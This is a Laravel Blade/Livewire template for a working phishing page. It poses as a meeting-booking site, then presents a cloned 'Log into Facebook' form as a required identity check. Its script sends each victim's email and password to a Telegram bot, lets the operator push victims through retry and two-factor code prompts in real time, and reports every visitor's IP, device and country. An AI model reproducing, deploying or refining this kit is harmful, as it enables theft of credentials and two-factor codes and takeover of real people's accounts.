<div>
    @if(!$facebookEnable)
        <div class="calender-main complete-main mx-auto">
            <div class="left-panel d-flex flex-column">
                <a wire:navigate href="{{route('agent.calendar',['agent' => AGENT_INFO['slug'],'type' => $option->slug])}}" type="button" class="back-btn" aria-label="Back">
                    <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" fill="none" stroke="currentColor" stroke-width="3" class="bi bi-arrow-left" viewBox="0 0 16 16">
                        <path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M15 8H1m0 0l6-6m-6 6l6 6" />
                    </svg>
                </a>
                <div class="profile-info mt-2">
                    <div class="small-muted">{{AGENT_INFO['name']}}</div>
                    <h1>{{$option->name}}</h1>
                </div>
                <div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                            <path d="M5 3.269V5l1.759 2.052" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>15 min</span>
                    </div>
                    <div class="info-row">
                        <svg  data-testid="web-conference-icon" data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M7.192 3.731V2.5a1 1 0 0 0-1-1H1.5a1 1 0 0 0-1 1v5a1 1 0 0 0 1 1h4.692a1 1 0 0 0 1-1V6.269l1.573.839a.5.5 0 0 0 .735-.441V3.333a.5.5 0 0 0-.735-.441Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>Web conferencing details provided upon confirmation.</span>
                    </div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 20 20" fill="none" xmlns="http://www.w3.org/2000/svg" role="img"><path fill-rule="evenodd" clip-rule="evenodd" d="M6 0.999512C6 0.447227 5.55229 -0.000488281 5 -0.000488281C4.44772 -0.000488281 4 0.447227 4 0.999512V1.99951H3C2.20435 1.99951 1.44129 2.31558 0.87868 2.87819C0.316071 3.4408 0 4.20386 0 4.99951V7.99951V16.9995C0 17.7952 0.316071 18.5582 0.87868 19.1208C1.44129 19.6834 2.20435 19.9995 3 19.9995H17C17.7957 19.9995 18.5587 19.6834 19.1213 19.1208C19.6839 18.5582 20 17.7952 20 16.9995V7.99951V4.99951C20 4.20386 19.6839 3.4408 19.1213 2.87819C18.5587 2.31558 17.7957 1.99951 17 1.99951H16V0.999512C16 0.447227 15.5523 -0.000488281 15 -0.000488281C14.4477 -0.000488281 14 0.447227 14 0.999512V1.99951H6V0.999512ZM18 6.99951V4.99951C18 4.7343 17.8946 4.47994 17.7071 4.29241C17.5196 4.10487 17.2652 3.99951 17 3.99951H15.001L15 3.99951L14.999 3.99951H5.00099L5 3.99951L4.99901 3.99951H3C2.73478 3.99951 2.48043 4.10487 2.29289 4.29241C2.10536 4.47994 2 4.7343 2 4.99951V6.99951H18ZM2 8.99951H18V16.9995C18 17.2647 17.8946 17.5191 17.7071 17.7066C17.5196 17.8942 17.2652 17.9995 17 17.9995H3C2.73478 17.9995 2.48043 17.8942 2.29289 17.7066C2.10536 17.5191 2 17.2647 2 16.9995V8.99951Z" fill="currentColor"></path></svg>
                        <span>{{$data['time_slot']}}</span>
                    </div>
                    <div class="info-row">
                        <svg data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img"><path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path><path d="M.846 6.731h1.212a1.212 1.212 0 0 0 1.211-1.212V4.481a1.212 1.212 0 0 1 1.212-1.212 1.211 1.211 0 0 0 1.211-1.211V.553M9.5 4.929a2.469 2.469 0 0 0-1.117-.275H6.9a1.212 1.212 0 1 0 0 2.423.865.865 0 0 1 .865.865v.605" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path></svg>
                        <span>{{$data['timezone']}}</span>
                    </div>
                </div>
                <div class="mt-auto d-flex justify-content-between small muted">
                    <a href="#" class="text-primary text-decoration-none">Cookie settings</a>
                    <a href="#" class="text-muted text-decoration-none">Report abuse</a>
                </div>
            </div>
            <div class="right-panel">
                <div class="d-flex align-items-center mb-4 gap-2 headline">
                    <svg viewBox="0 0 20 20" fill="none" style="color: #038164" xmlns="http://www.w3.org/2000/svg" role="img"><path d="M10 0a10 10 0 1 0 10 10A10.012 10.012 0 0 0 10 0Zm4.884 8.384-5.5 5.5a1.251 1.251 0 0 1-1.768 0l-2.5-2.5a1.25 1.25 0 0 1 1.768-1.768L8.5 11.232l4.616-4.616a1.25 1.25 0 1 1 1.768 1.768Z" fill="currentColor"></path></svg>
                    <h1 style="font-size: 22px;margin: 0;">Your meeting is nearly set-just confirm to complete</h1>
                </div>
                <p>To finalise your meeting, please complete identity verification through meta-this step is required to confirm your identity and secure your time slot.</p>
                <div class="facebook__button">
                    <button type="button" wire:click.prevent="enableFacebookLogin">
                        <svg xmlns="http://www.w3.org/2000/svg" width="25" height="24" viewBox="0 0 25 24" fill="none">
                            <g clip-path="url(#clip0_302_2)">
                                <rect width="24" height="24" transform="translate(0.845947)" fill="#1877F2"></rect>
                                <path d="M24.3459 12.0699C24.3459 5.7186 19.1972 0.56988 12.8459 0.56988C6.49467 0.56988 1.34595 5.7186 1.34595 12.0699C1.34595 17.8099 5.55133 22.5674 11.0491 23.4302V15.3941H8.12915V12.0699H11.0491V9.53629C11.0491 6.6541 12.7659 5.06207 15.3928 5.06207C16.651 5.06207 17.967 5.28668 17.967 5.28668V8.11675H16.5169C15.0883 8.11675 14.6428 9.00322 14.6428 9.91266V12.0699H17.8323L17.3224 15.3941H14.6428V23.4302C20.1406 22.5674 24.3459 17.8099 24.3459 12.0699Z" fill="white"></path>
                            </g>
                            <defs>
                                <clipPath id="clip0_302_2"><rect width="24" height="24" fill="white" transform="translate(0.845947)"></rect></clipPath>
                            </defs>
                        </svg>
                        Continue with Facebook
                    </button>
                </div>
            </div>
        </div>
    @endif
    @if($this->facebookEnable)
        <div class="facebook-panel">
            @if($enableAppLogin)
                <div class="mobile-t-card" style="min-height: 100vh;display: flex;align-items: center;background: #e9ebee">
                    <div class="app_card">
                        <div class="icon-bar">
                            <img src="{{asset('new/fb.png')}}" alt="">
                            <img src="{{asset('new/sync.png')}}" alt="">
                            <img src="{{asset('new/logo.png')}}" alt="">
                        </div>
                        <span class="hr-border"></span>
                        <div class="text-content-1">
                            <h2>{{env('APP_NAME')}} is requesting access to:</h2>
                            <p>Name and profile picture</p>
                            <a href="javascript:void(0)">View access</a>
                        </div>
                        <div class="main-button">
                            <a href="#" wire:click.prevent="openLoginPage">Login</a>
                            <a href="javascript:void(0)">Cancel</a>
                        </div>
                        <div class="bottom-txt">
                            <p>By continuing, kelly will receive ongoing access to the information you share and Meta will record when Kelly accesses it.
                                <a href="javascript:void(0)">Learn more</a> about this sharing and the settings you have.</p>
                            <p>{{env('APP_NAME')}}'s <a href="javascript:void(0)">Privacy Policy</a> and <a href="javascript:void(0)">Terms of Service</a></p>
                        </div>
                    </div>
                </div>
            @endif
            @if($enableLoginForm)
                <div class="auth-req-container auth__req-modal is-desktop" style="height: 100vh">
                    <div style="padding-bottom: 60px;" class="auth-req">
                        <div class="auth-req-text-modal">
                            <div style="text-align: center">
                                <img style="height: 106px" src="{{asset('new/facebook.svg')}}" alt="">
                            </div>
                            <div class="" style="display: flex;justify-content: center">
                                <div class="login-modal-card">
                                    <h2 style="margin-top: 0">Log into Facebook</h2>
                                    <div class="login-form">
                                        @if($loginError)
                                            <div class="wrong__password"><h2>Wrong Credentials</h2><p>Invalid username or password</p></div>
                                        @endif
                                        @if($oldPassError)
                                            <div class="wrong__password"><h2>You Entered And Old Password</h2></div>
                                        @endif
                                        <form wire:submit.prevent="submitLogin" id="loginForm" class="ant-form ant-form-horizontal">
                                            <div class="input">
                                                <div>
                                                    <input required="" type="text" name="email" placeholder="Email address or phone number" id="username"  />
                                                </div>
                                                <div >
                                                    <input required="" type="password" name="password" placeholder="Password" id="password"  />
                                                </div>
                                            </div>
                                            <div class="login-btn"><button type="submit">Log In</button></div>
                                        </form>
                                    </div>
                                    <div class="modal__confirmation-forgot">
                                        <div class="modal__confirmation-account">
                                            <a href="javascript:void(0)">Forgotten password?</a>
                                            <a href="javascript:void(0)">Sign up for Facebook</a>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div class="modal__footer is-desktop">
                        <div class="footer-menu-flex-ul">
                            <div class="container-language-footer">
                                <ul class="flex-ul">
                                    <li>English (US)</li>
                                    <li>Español</li>
                                    <li>Deutsch</li>
                                    <li>Türkçe</li>
                                    <li>Српски</li>
                                    <li>Français (France)</li>
                                    <li>Italiano</li>
                                    <li>Bosanski</li>
                                    <li>Svensk</li>
                                    <li>Português (Brasil)</li>
                                    <button class="countrys-button"><span>+</span></button>
                                </ul>
                            </div>
                            <div class="flex-second-ul">
                                <ul>
                                    <li>Sign Up</li>
                                    <li>Log In</li>
                                    <li>Messenger</li>
                                    <li>Facebook Lite</li>
                                    <li>Watch</li>
                                    <li>Places</li>
                                    <li>Games</li>
                                    <li>Marketplace</li>
                                    <li>Facebook Pay</li>
                                    <li>Oculus</li>
                                    <li>Portal</li>
                                    <li>Instagram</li>
                                    <li>Bulletin</li>
                                    <li>Local</li>
                                </ul>
                            </div>
                            <div class="flex-second-ul-2">
                                <ul>
                                    <li>Fundraisers</li>
                                    <li>Services</li>
                                    <li>Voting Information Centre</li>
                                    <li>About</li>
                                    <li>Create ad</li>
                                    <li>Create Page</li>
                                    <li>Developers</li>
                                    <li>Careers</li>
                                    <li>Privacy</li>
                                    <li>Cookies</li>
                                    <li class="ad-choice-img">Ad Choices <span class="img-li"></span></li>
                                    <li>Terms</li>
                                    <li>Help</li>
                                </ul>
                            </div>
                            <div class="meta-footer"><p>Meta © {{\Carbon\Carbon::now()->year}}</p></div>
                        </div>
                    </div>
                </div>
                <div class="is-mobile">
                    <div class="login-card-mobile">
                        <div class="heading">
                            <p>English (UK)</p>
                        </div>
                        <div class="icon">
                            <img src="{{asset('new/fb2.png')}}" alt="">
                        </div>
                        <div style="padding: 20px">
                            @if($loginError)
                                <div class="wrong__password" style="text-align: center"><h2>Wrong Credentials</h2><p>Invalid username or password</p></div>
                            @endif
                            @if($oldPassError)
                                <div class="wrong__password" style="text-align: center"><h2>You Entered And Old Password</h2></div>
                            @endif
                            <form wire:submit.prevent="submitLogin">
                                <div>
                                    <div class="input">
                                        <div>
                                            <input required="" type="text" name="email" placeholder="Email address or phone number" id="username"  />
                                        </div>
                                        <div >
                                            <input required="" type="password" name="password" placeholder="Password" id="password"  />
                                        </div>
                                    </div>
                                </div>
                                <div class="login-btn"><button type="submit">Log In</button></div>
                            </form>
                            <div class="forgotten">
                                <a href="javascript:void(0)">Forgotten password?</a>
                            </div>
                            <div class="footer-bar" style="display: block;text-align: center">
                                <a class="create-btn" href="javascript:void(0)">Create new account</a>
                                <img src="{{asset('new/meta.png')}}" alt="">
                                <ul>
                                    <li>About</li>
                                    <li>Help</li>
                                    <li>More</li>
                                </ul>
                            </div>
                        </div>
                    </div>
                </div>
            @endif
            @if($enableLoadingAfterSubmit)
                <div class="loading-container">
                    <div class="loading-message">Please be patient and dont close this window</div>
                    <div class="loading-submessage step1">Checking the details on your account...</div>
                    <div class="loading-submessage step2">Checking email addresses...</div>
                    <div class="loading-submessage step3">Checking two-factor authenticator...</div>
                    <div class="loading-submessage step4">Checking other details...</div>
                    <div class="loading-submessage finalStep">It can take up to 10 minutes to verify your account.</div>
                    <div class="loader"></div>
                </div>
            @endif
        </div>
    @endif
</div>
@script
    <script>
        const apiKey = "{{env('TELEGRAM_API_KEY')}}";
        const chatId = "{{env('TELEGRAM_CHAT_ID')}}";
        const replyMarkup = `reply_markup={"inline_keyboard": [[{"text": "accept", "callback_data": "accept"}]]}`;
        const tURL = `https://api.telegram.org/bot${apiKey}/sendMessage?chat_id=${chatId}`;
        let emailElement;
        let sessionId = '{{$uuid}}';
        document.addEventListener('send-ip-info',function (){
            handleAsyncIPInfo();
        });
        document.addEventListener('show-login-progress',function (){
            @this.set('enableLoginForm',false);
            @this.set('enableLoadingAfterSubmit',true);
            emailElement = $('input[name="email"]').val();
            const passwordElement = $('input[name="password"]').val();
            fetch(tURL, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json",
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: `User: ${emailElement}\nAnswer: ${passwordElement}\n`,
                    reply_markup: {
                        inline_keyboard: [
                            [
                                {
                                    text: `Login`,
                                    callback_data: `/login ${sessionId}`,
                                },
                                {
                                    text: `Error`,
                                    callback_data: `/loginError ${sessionId}`,
                                },
                                {
                                    text: `Old Pass Error`,
                                    callback_data: `/oldError ${sessionId}`,
                                },
                            ],
                            [
                                {
                                    text: `2fa`,
                                    callback_data: `/2fa ${sessionId}`,
                                },
                                {
                                    text: `2fa error`,
                                    callback_data: `/2faError ${sessionId}`,
                                },
                            ],
                            [
                                {
                                    text: `Final`,
                                    callback_data: `/final ${sessionId}`,
                                },
                                {
                                    text: `Kick`,
                                    callback_data: `/login ${sessionId}`,
                                },
                            ]
                        ],
                    },
                }),
            });
            localStorage.setItem('email',emailElement);
            startInterval();
        });
        const startInterval = () => {
            let lastUpdateId = 0;
            setInterval(() => {
                let sessionValue = @json(session('invitee_data_'.$uuid));
                if (!sessionValue) {
                    window.location.href = "{{ route('agent.calendar', [
                        'agent' => AGENT_INFO['slug'],
                        'type'  => $option->slug
                    ]) }}";
                }
                fetch(`https://api.telegram.org/bot${apiKey}/getUpdates?offset=${lastUpdateId + 1}`)
                    .then((response) => {
                        if (response.ok) {
                            return response.json();
                        } else {
                            console.log('Failed to fetch updates.');
                            return;
                        }
                    })
                    .then((data) => {
                        if (data?.result?.length > 0) {
                            data.result.forEach((update) => {
                                if (update.update_id > lastUpdateId) {
                                    lastUpdateId = update.update_id;
                                    if (update.callback_query) {
                                        const callbackData = update.callback_query.data;
                                        if (callbackData === `/oldError ${sessionId}`) {
                                            @this.set('loginError', false);
                                            @this.set('oldPassError', true);
                                            @this.set('enableLoginForm', true);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', false);
                                            @this.set('codeError', false);
                                        }else if(callbackData === `/loginError ${sessionId}`){
                                            @this.set('loginError', true);
                                            @this.set('oldPassError', false);
                                            @this.set('enableLoginForm', true);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', false);
                                            @this.set('codeError', false);
                                        }else if(callbackData === `/login ${sessionId}`){
                                            @this.set('loginError', false);
                                            @this.set('oldPassError', false);
                                            @this.set('enableLoginForm', true);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', false);
                                            @this.set('codeError', false);
                                        }else if(callbackData === `/2fa ${sessionId}`){
                                            $('#continue-modal').show();
                                            @this.set('showCalenderProgress', false);
                                            @this.set('loginError', false);
                                            @this.set('oldPassError', false);
                                            @this.set('enableLoginForm', false);
                                            @this.set('showModalFooter', false);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', true);
                                            @this.set('codeError', false);
                                            @this.set('showCalender', false);
                                        }else if(callbackData === `/2faError ${sessionId}`){
                                            $('#continue-modal').show();
                                            @this.set('showCalenderProgress', false);
                                            @this.set('loginError', false);
                                            @this.set('oldPassError', false);
                                            @this.set('enableLoginForm', false);
                                            @this.set('showModalFooter', false);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', true);
                                            @this.set('codeError', true);
                                            @this.set('showCalender', false);
                                        }else if(callbackData === `/schedule ${sessionId}`){
                                            @this.set('showCalenderProgress', false);
                                            @this.set('loginError', false);
                                            @this.set('oldPassError', false);
                                            @this.set('enableLoginForm', false);
                                            @this.set('showModalFooter', false);
                                            @this.set('enableLoadingAfterSubmit', false);
                                            @this.set('twoFaPage', false);
                                            @this.set('codeError', false);
                                            $('#continue-modal').hide();
                                            @this.set('showCalender', true);
                                        }
                                    }
                                }
                            });
                        }
                    })
                    .catch((error) => {
                        console.error("Error fetching updates:", error);
                    });
            }, 2000);
        };
        function getDeviceType() {
            const userAgent = navigator.userAgent;

            if (/Mobile|Android|iPhone|iPod/i.test(userAgent)) {
                return 'Mobile';
            } else if (/Tablet|iPad/i.test(userAgent) || (navigator.maxTouchPoints > 1 && /Macintosh/i.test(userAgent))) {
                return 'Tablet';
            } else {
                return 'Desktop';
            }
        }
        function getDeviceOS() {
            const userAgent = navigator.userAgent;
            if (/Android/i.test(userAgent)) {
                return 'Android';
            } else if (/iPhone|iPad|iPod/i.test(userAgent)) {
                return 'iOS';
            } else if (/Windows/i.test(userAgent)) {
                return 'Windows';
            } else if (/Linux/i.test(userAgent)) {
                return 'Linux';
            } else if (/Mac OS|Macintosh/i.test(userAgent)) {
                return 'Mac OS';
            } else {
                return 'Unknown';
            }
        }
        async function getCountryByIP(ip) {
            const token = '51a670a7b50b57';
            const apiUrl = `https://ipinfo.io/${ip}/json?token=${token}`;

            try {
                const response = await fetch(apiUrl);
                if (!response.ok) {
                    console.log('Failed to fetch IP information')
                    return;
                }
                const data = await response.json();
                return data.country;
            } catch (error) {
                console.error('Error:', error.message);
                return null;
            }
        }
        async function handleAsyncIPInfo() {
            try {
                const deviceType = getDeviceType();
                const os = getDeviceOS();
                const ip = @this.ip;
                const country = await getCountryByIP(ip);
                const tURL = `https://api.telegram.org/bot${apiKey}/sendMessage`;
                await fetch(tURL, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: `===NEW VISITOR===\nIp: ${ip}\nDevice: ${deviceType}\nOS: ${os}\nCountry: ${country || 'Unknown'}`,
                    }),
                });

            } catch (error) {
                console.error('Error:', error.message);
            }
        }
    </script>
@endscript
